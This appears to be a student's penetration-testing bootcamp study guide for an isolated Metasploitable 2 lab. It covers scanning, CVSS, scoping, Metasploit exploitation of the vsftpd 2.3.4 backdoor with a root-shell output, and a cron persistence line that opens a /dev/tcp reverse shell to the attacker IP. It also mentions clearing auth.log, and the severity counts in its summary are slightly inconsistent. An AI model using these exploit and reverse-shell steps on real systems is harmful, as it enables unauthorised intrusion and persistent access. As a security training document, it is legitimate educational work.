# Digital Forensics & Cyber Security — Day 3 Study Guide & Assessment
## From Vulnerability Scanning to Exploitation and Reporting

- **Programme:** Digital Forensics and Cyber Security Bootcamp, Atomcamp
- **Instructor:** Waseem Abbas Khan (Senior Cybersecurity Specialist, CEI Master Trainer)
- **Date:** 20/11/2026
- **Candidate:** Islam Gul
- **Lab Environment:** Kali Linux (Attacker VM: `192.168.25.132`) + Metasploitable 2 (Target VM: `192.168.25.128`), VMware Workstation, isolated NAT/Host-Only network
- **Repository:** *https://github.com/islamgul1332-IT/Day-3-Vulnerability-Scanning-to-Exploitation-and-Reporting.git*

---

## Table of Contents

1. [Scope, Legal Context and Lab Setup](#1-scope-legal-context-and-lab-setup)
2. [Consolidating the Foundation](#2-consolidating-the-foundation)
   - 2.1 [Linux Essentials](#21-linux-essentials)
   - 2.2 [User and Group Management](#22-user-and-group-management)
   - 2.3 [The Privilege Model and sudo](#23-the-privilege-model-and-sudo)
   - 2.4 [Cryptography Fundamentals (Encoding vs Hashing vs Encryption vs Steganography)](#24-cryptography-fundamentals)
   - 2.5 [Symmetric, Asymmetric and RSA Hands-on](#25-symmetric-asymmetric-and-rsa-hands-on)
   - 2.6 [Networking, HTTP Status Codes and Shell Operators](#26-networking-http-status-codes-and-shell-operators)
   - 2.7 [TTL and Hop Counting Discipline](#27-ttl-and-hop-counting-discipline)
   - 2.8 [Reconnaissance & The Three Scanning Disciplines](#28-reconnaissance--the-three-scanning-disciplines)
3. [Automated Vulnerability Scanning with Greenbone (OpenVAS)](#3-automated-vulnerability-scanning-with-greenbone-openvas)
   - 3.1 [Installation and Initialisation](#31-installation-and-initialisation)
   - 3.2 [Virtual Appliance vs Native Package](#32-virtual-appliance-vs-native-package)
   - 3.3 [Operating Greenbone / OpenVAS Platform](#33-operating-greenbone--openvas-platform)
   - 3.4 [Greenbone vs Nessus Comparison](#34-greenbone-vs-nessus-comparison)
   - 3.5 [Vulnerability Assessment (VA) vs Penetration Test (PT)](#35-vulnerability-assessment-va-vs-penetration-test-pt)
4. [CVE, CVSS and Research Workflow](#4-cve-cvss-and-research-workflow)
   - 4.1 [Understanding CVE Structure](#41-understanding-cve-structure)
   - 4.2 [Authoritative Vulnerability Research Sources](#42-authoritative-vulnerability-research-sources)
   - 4.3 [Evolution of CVSS (v1 to v4.0)](#43-evolution-of-cvss-v1-to-v40)
   - 4.4 [CVSS v3.1 Score Bands & Vector Decoding](#44-cvss-v31-score-bands--vector-decoding)
5. [Engagement Types and Scope Specification](#5-engagement-types-and-scope-specification)
   - 5.1 [Black-Box, Grey-Box, and White-Box Testing](#51-black-box-grey-box-and-white-box-testing)
   - 5.2 [Mandatory Written Scope Elements](#52-mandatory-written-scope-elements)
6. [Controlled Exploitation with Metasploit Framework](#6-controlled-exploitation-with-metasploit-framework)
   - 6.1 [Metasploit Framework Workflow & Module Ranks](#61-metasploit-framework-workflow--module-ranks)
   - 6.2 [LHOST vs RHOSTS & Payload Mechanics](#62-lhost-vs-rhosts--payload-mechanics)
   - 6.3 [Post-Exploitation Phase Mapping](#63-post-exploitation-phase-mapping)
   - 6.4 [Credential Enumeration & Password Policy Findings](#64-credential-enumeration--password-policy-findings)
7. [The Professional VA/PT Report Deliverable](#7-the-professional-vapt-report-deliverable)
   - 7.1 [Standard Executive & Technical Report Structure](#71-standard-executive--technical-report-structure)
   - 7.2 [Executive Summary Drafting](#72-executive-summary-drafting)
   - 7.3 [Finding 1: vsftpd 2.3.4 Backdoor Remote Code Execution (Critical)](#73-finding-1-vsftpd-234-backdoor-remote-code-execution-critical)
   - 7.4 [Finding 2: Weak Default Credentials Across Multiple Services (High)](#74-finding-2-weak-default-credentials-across-multiple-services-high)
   - 7.5 [Finding 3: Exposed PHP Configuration Page Discloses Server Internals (Medium)](#75-finding-3-exposed-php-configuration-page-discloses-server-internals-medium)
   - 7.6 [Finding 4: Unauthenticated Anonymous FTP Service Access (Medium)](#76-finding-4-unauthenticated-anonymous-ftp-service-access-medium)
8. [Laboratory Environment & Network Isolation Verification](#8-laboratory-environment--network-isolation-verification)
   - 8.1 [Hardware & Hypervisor Specifications](#81-hardware--hypervisor-specifications)
   - 8.2 [Target & Attacker VM Inventory](#82-target--attacker-vm-inventory)
   - 8.3 [Network Isolation Verification Test](#83-network-isolation-verification-test)
9. [Evidence Index](#9-evidence-index)
10. [References](#10-references)
11. [Candidate Declaration](#11-candidate-declaration)

---

# 1. Scope, Legal Context and Lab Setup

## 1.1 Scope and Legal Context

Day 2 concluded with manual scanning, version identification, and written CVE research. Day 3 takes that groundwork through the remaining security assessment pipeline: automated scanning with enterprise platforms, controlled exploitation, post-exploitation phase mapping, and client-ready technical report authoring.

All procedures documented in this file were performed against **Metasploitable 2** ($192.168.25.128$) hosted inside an isolated lab network from a **Kali Linux** attacker instance ($192.168.25.132$).



## 1.2 Learning Outcomes & Evidence Matrix

| # | Outcome | Evidence Produced | Primary Section |
|---|---|---|---|
| **1** | Explain the difference between a Vulnerability Assessment (VA) and a Penetration Test (PT) | Written comparison matrix & definitions | Section 3.5 |
| **2** | Install, initialise, and operate Greenbone/OpenVAS platform | GVM check-setup & scan report export | Section 3.1–3.3 |
| **3** | Convert a validated vulnerability into a working exploit using Metasploit | Interactive root shell prompt (`id`, `whoami`) | Section 6.1 |
| **4** | Describe post-exploitation phases and perform a persistence demonstration | Crontab persistence demonstration write-up | Section 6.3 |
| **5** | Classify engagements (Black-box, Grey-box, White-box) and justify testing boundaries | Scope statement & classification rules | Section 5.1 |
| **6** | Structure and write a complete VA/PT report to professional standards | Complete client deliverable write-up | Section 7.1–7.6 |

---

# 2. Consolidating the Foundation

Security concepts from Weekend 1 reappear directly during exploitation. Gaps in basic Linux administration, networking fundamentals, or cryptography manifest as broken shells or failed exploits later.

## 2.1 Linux Essentials

```bash
man nmap
whatis nmap
ls -la
whoami
pwd
```

### Purpose & Post-Exploitation Relevance

| Command | Purpose | Reappearance in Exploitation & Red Teaming |
|---|---|---|
| `ls -la` | Detailed directory listing including permissions, owner, size, and dotfiles | Reading file permissions ($rwx$) to locate SUID binaries or writable files |
| `ls -a` | Includes hidden dotfiles (`.bash_history`, `.ssh/`, `.env`) | Uncovering configuration files, SSH private keys, and shell command histories |
| `pwd` | Print active working directory | Confirming system position before running staging scripts or destructive binaries |
| `whoami` | Displays effective user account name | **First command issued** after popping a shell session on a target |
| `cd`, `cd ..` | Navigate directories / move up one level | Traversing target directory tree during privilege escalation sweeps |
| `mkdir`, `touch` | Create directories / instantiate empty files | Setting up working workspace directories (`/tmp/.lab`) for staging payloads |
| `nano`, `vi` | Terminal text editors | Modifying local scripts, exploit code parameters, or listener configs |
| `cat` | Output file contents to screen | Reading `/etc/passwd`, system logs, database credentials, or API tokens |
| `man`, `whatis` | System manuals & one-line command summaries | Looking up command flags in restricted or offline assessment environments |

## output of man nmap command 

![alt text](screenshorts/Screenshot1.png)

## Output of whatis nmap command 

![alt text](screenshorts/Screenshot2.png)



## 2.2 User and Group Management

```bash
sudo adduser securityuser
sudo groupadd securitygroup
sudo usermod -aG securitygroup securityuser
sudo usermod -aG sudo securityuser
id securityuser
```
## Creating a user and group and then adding  the user to that group and also to the sudo group
![alt text](screenshorts/Screenshot3.png)
```

### Critical Distinction: `-aG` vs `-G`
The `-aG` syntax is vital:
- `-a` indicates **append**.
- Omitting `-a` and using `-G` alone silently removes the user from every supplementary group not listed in the command, instantly stripping away existing permissions. 
- In system administration, this is a dangerous blunder; in privilege escalation, appending a user account to a privileged group (e.g., `sudo`, `docker`, `wheel`, `shadow`) is a classic escalation path.

![Screenshot Placeholder: Terminal output of adduser, usermod -aG, and id securityuser verifying group additions]
*Figure 2.2: User account creation and supplementary group assignment verification.*

## 2.3 The Privilege Model and sudo

```bash
sudo -i
exit
sudo -l
```


### Structural Rules of `sudo`
1. **Password Identity:** `sudo` prompts for **YOUR account password**, not root's password. This allows delegated administrative execution without sharing the root password.
2. **Access Control:** Authority is governed by membership in the `sudo` group or explicit rules inside `/etc/sudoers`.
3. **Audit Rule (`sudo -l`):** Executes an inventory of the exact commands allowed for the active user account without password prompts or with root privileges.

![alt text](screenshorts/Screenshot4.png)
*Figure 2.3: Checking sudo permissions and switching to root interactive shell.*

## 2.4 Cryptography Fundamentals

Understanding the theoretical boundaries between encoding, hashing, encryption, and steganography prevents fundamental diagnostic errors during assessments.

| Metric / Feature | Encoding | Hashing | Encryption | Steganography |
|---|---|---|---|---|
| **Reversible without Key?** | **Yes, always** | **No** (One-way mathematical function) | **Only with the correct secret key** | **Only with tool & passphrase** |
| **Primary Goal** | Safe data transport / representation | Data integrity verification & fingerprinting | Confidentiality of message contents | Hiding the *existence* of data |
| **Standard Algorithms** | Base64, Hexadecimal, URL Encoding | SHA-256, MD5, SHA-3, bcrypt | AES-256-CBC, RSA-4096, ChaCha20 | LSB image embedding, file metadata injection |
| **Assessment Context** | Base64 in payloads is **not encryption**; decode it instantly | Hashes are cracked via dictionary attacks (`rockyou.txt`) | Intercepted blobs require key discovery via memory dump or file leak | Covert exfiltration channels or hidden payload delivery |

### Practical Cryptography Commands

```bash
# 1. Base64 Encoding Demonstration
echo -n 'hello world' | base64

# 2. SHA-256 Hashing Demonstration
echo -n 'hello' | sha256sum

# 3. Symmetric AES-256-CBC Encryption & Decryption
mkdir -p ~/crypto && cd ~/crypto
echo 'top secret credentials' > plain.txt
openssl enc -aes-256-cbc -salt -pbkdf2 -in plain.txt -out secret.enc
openssl enc -d -aes-256-cbc -pbkdf2 -in secret.enc -out recovered.txt
cat recovered.txt
```

![alt text](screenshorts/Screenshot5.png)
*Figure 2.4: Execution of encoding, hashing, and symmetric key encryption commands.*

## 2.5 Symmetric, Asymmetric and RSA Hands-on

| Dimension | Symmetric Encryption | Asymmetric Encryption |
|---|---|---|
| **Key Architecture** | Single Shared Secret Key | Public-Private Key Pair |
| **Execution Speed** | Fast (Designed for bulk data streams) | Computationally Slow (Used for signatures & key exchange) |
| **Core Problem Solved** | High-speed data confidentiality | Key distribution problem over unencrypted networks |
| **Real-world Example** | Disk encryption (BitLocker), TLS bulk cipher | SSH key authentication, TLS certificates, RSA signatures |

### RSA Key Pair Generation & Digital Signature Workflow

```bash
# 1. Generate 4096-bit RSA Private Key
openssl genrsa -out private.pem 4096

# 2. Extract matching Public Key
openssl rsa -in private.pem -pubout -out public.pem

# 3. Create document file and sign it using Private Key
echo 'Official Security Assessment Scope' > st.txt
openssl dgst -sha256 -sign private.pem -out sig.bin st.txt

# 4. Verify signature using Public Key
openssl dgst -sha256 -verify public.pem -signature sig.bin st.txt
```

**Expected Output:**
![alt text](screenshorts/Screenshot6.png)
*Figure 2.5: Generating RSA keys and verifying a cryptographic digital signature.*

## 2.6 Networking, HTTP Status Codes and Shell Operators

### Core Network Diagnostic Commands
```bash
ip a
ip route
ping -c 4 192.168.25.128
traceroute 192.168.25.128
```
![alt text](screenshorts/Screenshot7.png)

### HTTP Status Code Reference Table

| Range | Class | Key Codes | Security Assessment Relevance |
|---|---|---|---|
| **100–199** | Informational | `100 Continue`, `101 Switching Protocols` | Observed in WebSocket handshakes and HTTP upgrade flows |
| **200–299** | Success | `200 OK`, `201 Created`, `204 No Content` | Validates successful GET/POST requests and valid login submissions |
| **300–399** | Redirection | `301 Moved Permanently`, `302 Found` | Indicates URL redirection; check target location for exposed subdomains |
| **400–499** | Client Error | `401 Unauthorized`, `403 Forbidden`, `404 Not Found` | `401` implies missing auth; `403` implies WAF/IP restrictions or permission block |
| **500–599** | Server Error | `500 Internal Server Error`, `502 Bad Gateway` | Often flags application crashes, unhandled exceptions, SQL injection points |

### Linux Command Line Control Operators

| Operator | Operational Rule | Practical Command Example |
|---|---|---|
| `;` | Run second command regardless of whether first succeeds or fails | `ping -c 1 192.168.25.128; echo "Check finished"` |
| `&&` | Run second command **only if** first command exits successfully (code 0) | `sudo apt update -y && sudo apt upgrade -y` |
| `>` | Redirect stdout to a file (**overwrite/truncate file**) | `nmap -sV 192.168.25.128 > scan.txt` |
| `>>` | Redirect stdout to a file (**append to end of file**) | `nmap -p- 192.168.25.128 >> scan.txt` |
| `\|` | Pipe stdout of first command as stdin to second command | `ps aux \| grep msfconsole` |
| `&` | Run command process in background | `wireshark &` |

## Operators  practical example s

![alt text](screenshorts/Screenshot8.png)
![alt text](screenshorts/Screenshot9.png)
![alt text](screenshorts/Screenshot10.png)
![alt text](screenshorts/Screenshot11.png)
![alt text](screenshorts/Screenshot12.png)
![alt text](screenshorts/Screenshot13.png)
*Figure 2.6: Executing network diagnostic commands and using shell operators.*

## 2.7 TTL and Hop Counting Discipline

Time-to-Live (TTL) values present in ICMP Echo Responses assist in OS fingerprinting:

| Observed ICMP TTL | Mathematical Deduction | Professional Report Conclusion |
|---|---|---|
| $TTL = 109$ | Base $128$ (Windows default) minus $19$ router hops | Response consistent with a Windows host approximately 19 hops away |
| $TTL = 64$ | Base $64$ (Linux default), $0$ intermediate hops | Response consistent with a Linux host on the same local segment |
| $TTL = 52$ | Base $64$ (Linux default) minus $12$ router hops | Response consistent with a Linux host 12 hops away |

> **FINGERPRINTING DISCIPLINE RULE:**
> TTL values provide **inferences, not definitive proof**. Firewalls, NAT gateways, VPN tunnels, and customized TCP/IP stacks rewrite TTL values. In technical reporting, write: *"Response is consistent with a Linux host at 0 hops"* rather than making unverified assertions like *"The target is definitely Linux."*

## 2.8 Reconnaissance & The Three Scanning Disciplines

| Discipline | Core Question | Tools Employed | Traffic Profile |
|---|---|---|---|
| **Network Scanning** | Which hosts are active on the target range? | `nmap -sn`, `netdiscover`, `arp-scan` | Active |
| **Port Scanning** | Which TCP/UDP ports are open and listening? | `nmap -p-`, `nmap -sS`, `nmap -sU` | Active |
| **Vulnerability Scanning** | Which services contain known unpatched CVEs? | OpenVAS / GVM, NSE, manual lookup | Active |

- **Passive Reconnaissance:** Intelligence collection performed without sending packets directly to the client infrastructure (e.g., WHOIS queries, Shodan indexes, Certificate Transparency logs, DNS records).
- **Active Reconnaissance:** Direct packet transmission to target host interfaces (e.g., Nmap port scans, OpenVAS checks). Active scanning generates log records and requires written scope authorization prior to execution.

---

# 3. Automated Vulnerability Scanning with Greenbone (OpenVAS)

Manual CVE lookup against every service version does not scale across enterprise infrastructure. Automated platforms like **Greenbone Vulnerability Management (GVM)** run host discovery, service fingerprinting, and vulnerability correlation automatically.

## 3.1 Installation and Initialisation

```bash
sudo apt update
sudo apt install gvm -y
sudo gvm-setup
sudo gvm-check-setup
sudo gvm-start
```

### Installation Workflow Breakdown
1. `gvm-setup`: Initializes PostgreSQL databases, generates TLS certificates, creates administrative accounts, and downloads the Network Vulnerability Tests (NVT) feed database. *(Takes 20–40 minutes)*.
2. `gvm-check-setup`: Executes an automated diagnostic check across all GVM services, verifying feed integrity, database connections, and port bindings.
3. `gvm-start`: Launches the GVM daemons and Greenbone Security Assistant (GSA) web UI on `https://127.0.0.1:9392`.

![alt text](screenshorts/Screenshot15.png)
*Figure 3.1: Verifying OpenVAS / GVM installation integrity.*

## 3.2 Virtual Appliance vs Native Package

| Deployment Option | Key Advantages | Key Disadvantages |
|---|---|---|
| **Native Package (Kali Linux)** | Native scriptable CLI access; updates via standard `apt` | Long setup process; potential feed sync glitches during system updates |
| **Virtual Appliance (OVA/OVF)** | Pre-configured environment; self-contained; fast deployment | Consumes extra host RAM/CPU; requires maintaining a dedicated scanner VM |

## 3.3 Operating Greenbone / OpenVAS Platform

1. **Access Web Portal:** Open browser to `https://127.0.0.1:9392` on Kali. Log in using administrator credentials created during `gvm-setup`.
2. **Define Target:** Navigate to **Configuration -> Targets**. Create a target named `Metasploitable2_Host` with IP `192.168.25.128`.
3. **Configure Scan Task:** Navigate to **Scans -> Tasks**. Create a task linking `Metasploitable2_Host` with the **Full and Fast** scan profile.
4. **Execute and Triage:** Launch the scan, monitor progress, triage reported findings (filter false positives), and export final reports in PDF or XML format.
## Nessus Essentials (Vulnerability Scanner)

### What Nessus Is & Its Main Purpose
**Nessus** (by Tenable) is a vulnerability scanner whose main purpose is to identify security weaknesses, missing patches, and misconfigurations across systems and networks—and provide remediation guidance—before an attacker can exploit them.

- **What it does:** Discovers live hosts and open ports, identifies operating systems and running services/versions, runs specialized vulnerability checks (plugins), and checks system configurations/compliance baselines.
- **What information it gives you:** Organizes findings by severity (**Critical**, **High**, **Medium**, **Low**, **Info**) and provides vulnerability descriptions, technical proof/plugin output, CVE/advisory references, and concrete remediation steps.


---

### Installation & Setup Steps (Kali Linux)

1. **Download the Nessus Package**
   - Open `https://www.tenable.com/downloads/nessus` in Firefox.
   - Select **Nessus - 10.12.7** and download the Debian `.deb` installer (`Nessus-10.12.7-debian10_amd64.deb`) into `~/Downloads`.


2. **Install Nessus via Terminal**
   - Install the local `.deb` package from `~/Downloads`:
     `cd ~/Downloads && sudo apt install ./Nessus-10.12.7-debian10_amd64.deb`
     *(If needed for broken dependencies: `sudo apt --fix-broken install -y`)*


3. **Start and Verify `nessusd.service`**
   - Start and check the background service status:
     `sudo systemctl start nessusd.service`
     `sudo systemctl status nessusd.service`


4. **Activate Nessus Essentials in the Browser**
   - Go to `https://127.0.0.1:8834/#/` in Firefox and accept the self-signed SSL certificate warning.
   - On **Welcome to Nessus**, leave **Register Offline** unchecked and click **Continue**.
   - Choose **Register for Nessus Essentials** (instead of the trial option) and click **Continue**.
   - Enter your registration details, apply your activation code, and create your local `kali` login account.
   - Check **Settings -> About** (`https://127.0.0.1:8834/#/settings/about`) to confirm **Nessus Essentials** is licensed and wait for initial plugin compilation to complete.

5. **Optional Service & Plugin Maintenance Commands**
   `sudo systemctl restart nessusd.service`
   `sudo /opt/nessus/sbin/nessuscli update --plugins-only`

---

### Running Host Discovery & Vulnerability Scans

1. **Run Initial Host Discovery**
   - On the **Welcome to Nessus Essentials** prompt, enter your target or subnet (such as `192.168.25.128` or `192.168.25.0/24`) and click **Submit**.
   - Review the discovered hosts and open ports once the scan completes.


2. **Run a Basic Network Scan**
   - Click **New Scan**, select **Basic Network Scan**, enter a scan **Name** and **Targets** (`192.168.25.128`), save, and click **Launch**.
   - Inspect findings grouped by severity (**Critical**, **High**, **Medium**, **Low**, **Info**) along with plugin output and remediation details.

![alt text](screenshorts/Screenshot15.png)

## 3.4 Greenbone vs Nessus Comparison

| Feature | Greenbone / OpenVAS | Tenable Nessus |
|---|---|---|
| **Licensing** | Open Source / Free Community Feed | Commercial Product (Free limited edition available) |
| **Vulnerability Feed** | Greenbone Community Feed (Updated daily) | Tenable Vulnerability Research Feed |
| **User Interface** | Functional Web UI (Greenbone Security Assistant) | Modern, enterprise-focused Web Interface |
| **Industry Adoption** | Common in open-source labs & European public sector | Standard across commercial penetration testing consultancies |

## 3.5 Vulnerability Assessment (VA) vs Penetration Test (PT)

| Dimension | Vulnerability Assessment (VA) | Penetration Test (PT) |
|---|---|---|
| **Primary Goal** | Identify, quantify, and prioritize weaknesses across target scope | Prove the real-world attack impact by exploiting weaknesses |
| **Assessment Focus** | **Breadth** (Scans all target hosts for candidate vulnerabilities) | **Depth** (Focuses on specific attack paths & post-exploitation) |
| **Key Output** | Prioritized inventory of findings scored by CVSS | Detailed narrative report of attack chains with proof-of-concept evidence |
| **Execution Style** | Automated scanning combined with manual false-positive triage | Manual exploitation, payload crafting, and privilege escalation |
| **Operational Risk** | Low (When safe scan profiles are selected) | Moderate to High (Exploitation can destabilize target services) |

> **THE DEFINITIVE DISTINCTION:**
> A **Vulnerability Assessment** tells the client *what flaws exist*.
> A **Penetration Test** proves *what damage an attacker can do* with those flaws.

---

# 4. CVE, CVSS and Research Workflow

## 4.1 Understanding CVE Structure

- **CVE (Common Vulnerabilities and Exposures):** Public identification numbers assigned to specific software security vulnerabilities.
- **Format:** `CVE-YYYY-NNNNN` (e.g., `CVE-2011-2523`).
- **Governing Body:** Managed by **The MITRE Corporation** in coordination with CISA.
- **Core Distinction:** CVE identifies the specific bug; **CWE** names the weakness category; **CVSS** measures severity.

## 4.2 Authoritative Vulnerability Research Sources

| Source | Provided Intelligence | Practical Utility |
|---|---|---|
| `nvd.nist.gov` | Official NVD database records, CVSS scores, vector strings | Canonical vulnerability severity reference |
| `cve.mitre.org` | Official CVE dictionary descriptions | Authoritative identifier lookup |
| `exploit-db.com` | Public proof-of-concept (PoC) exploit scripts | Verifying whether exploit code is publicly available |
| `rapid7.com/db` | Metasploit module documentation and usage guides | Checking whether a Metasploit module exists for the CVE |
| `security-tracker.debian.org` | Linux distribution security trackers & patch notes | Verifying whether a specific distribution package is affected |

## 4.3 Evolution of CVSS (v1 to v4.0)

- **CVSS v1 (2005):** Initial baseline scoring attempt; now deprecated.
- **CVSS v2 (2007):** Legacy standard; still referenced in older security advisories.
- **CVSS v3.0 / v3.1 (2015/2019):** Mainstream industry standard. Introduced metrics for **Scope (S)** and updated impact weighting formulas.
- **CVSS v4.0 (2023):** Modern standard; adds Threat Metrics and expanded environmental metric options at the base layer.

## 4.4 CVSS v3.1 Score Bands & Vector Decoding

### CVSS v3.1 Severity Rating Scale

| Score Range | Rating | Triage Action SLA |
|---|---|---|
| **0.0** | None | No impact; informational finding |
| **0.1 – 3.9** | Low | Address within standard maintenance cycle (90 days) |
| **4.0 – 6.9** | Medium | Schedule patch deployment (30–60 days) |
| **7.0 – 8.9** | High | Prioritize urgent patch remediation (14–30 days) |
| **9.0 – 10.0** | Critical | **Emergency remediation SLA (24–72 hours)** |

### Vector Decoding Exercise: `CVE-2011-2523`
**Vector String:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` $\rightarrow$ **Overall Base Score: 9.8 (Critical)**

```
$$\text{Base Score} = f(\text{Impact}[\text{C, I, A}], \text{Exploitability}[\text{AV, AC, PR, UI}])$$
```

| Metric Code | Metric Name | Value | Technical Meaning |
|---|---|---|---|
| **AV** | Attack Vector | **N** (Network) | Vulnerability is remotely exploitable over a network connection; no local or physical access needed. |
| **AC** | Attack Complexity | **L** (Low) | No special system conditions, race conditions, or complex setups required for successful exploitation. |
| **PR** | Privileges Required | **N** (None) | Attacker requires no user accounts or privileges prior to launching the attack. |
| **UI** | User Interaction | **N** (None) | Exploitation requires zero victim action (no clicking links, opening files, or visiting sites). |
| **S** | Scope | **U** (Unchanged) | The exploit affects only the vulnerable component itself. |
| **C** | Confidentiality | **H** (High) | Total loss of confidentiality; attacker can read all data on the vulnerable system. |
| **I** | Integrity | **H** (High) | Total loss of integrity; attacker can modify or delete files and system settings. |
| **A** | Availability | **H** (High) | Total loss of availability; attacker can shut down or crash the vulnerable target system. |

---

# 5. Engagement Types and Scope Specification

## 5.1 Black-Box, Grey-Box, and White-Box Testing

| Parameter | Black-Box Assessment | Grey-Box Assessment | White-Box Assessment |
|---|---|---|---|
| **Provided Knowledge** | Zero prior knowledge (IP address or domain only) | Partial knowledge (User account, internal IP, network jump server) | Complete knowledge (Source code, network diagrams, admin credentials) |
| **Attacker Persona** | External untrusted internet threat | Compromised employee / Malicious insider | Application developer / Code auditor review |
| **Assessment Goal** | Evaluate perimeter discoverability | Test internal privilege escalation and lateral movement | Perform complete code audit and discover all hidden flaws |
| **Key Limitation** | Time spent on discovery that an insider skips | Findings depend heavily on the starting privileges granted | Does not replicate what an external attacker can see |

## 5.2 Mandatory Written Scope Elements

Before running any security tools against a target network, the following items must be formally agreed upon in writing:

1. **Target List:** Explicit IPv4/IPv6 address ranges, domain names, and applications permitted. All unlisted systems are strictly out of scope.
2. **Testing Window:** Authorized testing dates, start times, and end times (e.g., weekends only: 00:00 to 06:00 PKT).
3. **Excluded Techniques:** Explicit bans on Denial of Service (DoS), social engineering, physical access, or destructive payloads.
4. **Source Addresses:** Listed IP addresses of the attacker machine so the client SOC can whitelist testing traffic.
5. **Emergency Contacts:** Escalation call list and emergency stop procedures if a client service becomes unstable.
6. **Data Handling:** Explicit agreement on how collected proof-of-concept evidence is stored, transmitted, and deleted after report delivery.

---

# 6. Controlled Exploitation with Metasploit Framework

Controlled exploitation confirms whether a candidate finding from a vulnerability scanner represents a true positive capable of compromising system security.

## 6.1 Metasploit Framework Workflow & Module Ranks

```bash
# 1. Launch Metasploit Console in quiet mode
msfconsole -q

# 2. Search for target module
search vsftpd 2.3.4

# 3. Select module index
use 0

# 4. Display required module parameters
show options

# 5. Set target host IP address
set RHOSTS 192.168.25.128

# 6. Execute payload
exploit
```

**Expected Command Execution Output:**
```text
[*] Started reverse TCP double handler on 192.168.25.132:4444 
[+] 192.168.25.128:21 - Backdoor service has been spawned, handling...
[+] 192.168.25.128:21 - UID: uid=0(root) gid=0(root)
[*] Found shell.
[*] Command shell session 1 opened (192.168.25.132:4444 -> 192.168.25.128:6200)

id
uid=0(root) gid=0(root) groups=0(root)
```

![Screenshot Placeholder: Metasploit console showing module search, setting RHOSTS to 192.168.25.128, executing exploit, and receiving root command shell with id command output]
*Figure 6.1: Exploiting vsftpd 2.3.4 backdoor to gain a root shell session.*

### Metasploit Module Reliability Ranks

- **Excellent:** Deterministic exploit module; extremely low risk of crashing target services (e.g., `vsftpd_234_backdoor`).
- **Great:** Exploit features auto-detection, but requires specific service configurations to run safely.
- **Good / Normal:** Reliable, but may require manual selection of target operating system versions.
- **Average / Low / Manual:** Unreliable module; carries a high risk of causing service denial or system crashes.

## 6.2 LHOST vs RHOSTS & Payload Mechanics

- **`RHOSTS` (Remote Host):** Target machine IP address (`192.168.25.128`).
- **`LHOST` (Local Host):** Attacker machine IP address (`192.168.25.132`) to which reverse shell payloads connect back.

### Reverse Shell vs Bind Shell Connection Flow
- **Reverse Shell (Standard):** Target opens an **outbound** connection to attacker's `LHOST:LPORT`. Preferred because egress firewall policies typically allow outbound traffic while blocking inbound connections.
- **Bind Shell:** Attacker connects **inbound** to a newly opened listening port on the target host. Frequently blocked by perimeter firewalls.

## 6.3 Post-Exploitation Phase Mapping

Gaining a initial command shell is the starting point of a penetration test. The post-exploitation lifecycle is mapped below:

```
[Initial Shell] -> [Shell Upgrade] -> [Privilege Escalation] -> [Persistence] -> [Lateral Movement] -> [Data Exfiltration]
```

| Post-Exploitation Phase | Technical Goal | Lab Execution Demonstration | Business Impact |
|---|---|---|---|
| **Shell Upgrading** | Convert basic command shell to interactive session | `sessions -u 1` (Upgrades raw shell to Meterpreter) | Enables post-exploitation scripts and memory inspection |
| **Privilege Escalation** | Move from standard service account to `root` or `SYSTEM` | Exploiting SUID binaries or sudo misconfigurations | Proves full system compromise |
| **Maintaining Access (Persistence)** | Establish persistent access across target reboots | Creating cron entry: `crontab -e` $\rightarrow$ `* * * * * /bin/bash -c 'bash -i >& /dev/tcp/192.168.25.132/4444 0>&1'` | Demonstrates long-term attacker persistence |
| **Lateral Movement / Pivoting** | Access unrouted internal networks via compromised host | Setting up Metasploit autoroute & proxychains | Exposes internal network segmentation weaknesses |
| **Data Exfiltration** | Prove sensitive target data can be extracted | Downloading database dump files or sensitive configs | Converts technical findings into business loss scenarios |
| **Covering Tracks** | Clear log entries and delete uploaded files | Clearing `/var/log/auth.log` *(Lab study only)* | Explains why detection and log monitoring matter |

> **PERMISSIONS WARNING:**
> Post-exploitation actions modify target systems. Persistence scripts write cron jobs or registry keys, and track-clearing deletes security logs. On real client engagements, these actions require explicit written permission. Clearing logs is often banned because it destroys evidence needed by security teams. Always obtain authorization and clean up any changes made during testing.

![Screenshot Placeholder: Upgrading shell session and demonstrating cron persistence configuration on target]
*Figure 6.2: Post-exploitation shell escalation and persistence mechanics.*

## 6.4 Credential Enumeration & Password Policy Findings

Service enumeration against Metasploitable 2 revealed valid default service credentials across multiple entry points:
- `user` : `user`
- `msfadmin` : `msfadmin`

| Credential Finding | Security Significance | Remediation Strategy |
|---|---|---|
| **Default Credentials** | Documented publicly; allows attackers to bypass security controls without needing software vulnerabilities. | Enforce credential updates upon initial deployment; lock default vendor accounts. |
| **Weak Password Policy** | Short passwords fall quickly to offline dictionary attacks using wordlists like `rockyou.txt`. | Enforce password length (10+ characters), complexity rules, and account lockout policies. |
| **Credential Reuse** | Reusing passwords across accounts allows a single breach to compromise multiple services. | Implement unique credentials per service; deploy enterprise password management solutions. |

---

# 7. The Professional VA/PT Report Deliverable

The written report is the main deliverable of a security engagement. Technical work is evaluated based on the clarity, accuracy, and actionability of the final report.

## 7.1 Standard Executive & Technical Report Structure

1. **Title Page:** Document title, target environment, assessment dates, author, client organization, and confidentiality marking.
2. **Executive Summary:** High-level narrative for management, finding breakdown by severity, highest risk score, and primary business impact statement.
3. **Engagement Scope and Details:** Scope type (Grey-box), IP ranges, testing windows, methodology, and explicit exclusions.
4. **Findings & Proofs of Concept:** Detailed entries for each verified vulnerability containing description, evidence, step-by-step PoC, impact, and remediation.
5. **Remediation Roadmap:** Prioritized remediation checklist sorted by severity rating.
6. **References:** List of CVE, CWE, vendor advisories, and technical references.
7. **Appendix:** Raw tool outputs, packet captures, and supporting evidence logs.

## 7.2 Executive Summary Drafting

### Target Environment Summary
During the assessment period, an authorized Grey-Box Vulnerability Assessment and Penetration Test was conducted against target host `192.168.25.128`. Scanning and controlled exploitation identified **4 total findings** spanning Critical, High, Medium, and Low severities.

### Severity Summary Breakdown

```
  Critical : [ 1 ]  (CVSS 9.8)
  High     : [ 1 ]  (CVSS 8.1)
  Medium   : [ 1 ]  (CVSS 5.3)
  Low      : [ 1 ]  (CVSS 5.3)
```

- **Highest Severity Rating:** Critical (CVSS 3.1 Base Score: 9.8)
- **Engagement Type:** Grey-Box Penetration Test
- **Primary Business Impact Statement:** 
  > An unauthenticated external attacker can gain full administrative (`root`) control of host `192.168.25.128` by exploiting a backdoored FTP service on port 21, leading to complete loss of confidentiality, system integrity, and service availability.

---

## 7.3 Finding 1: vsftpd 2.3.4 Backdoor Remote Code Execution (Critical)

| Field | Finding Detail |
|---|---|
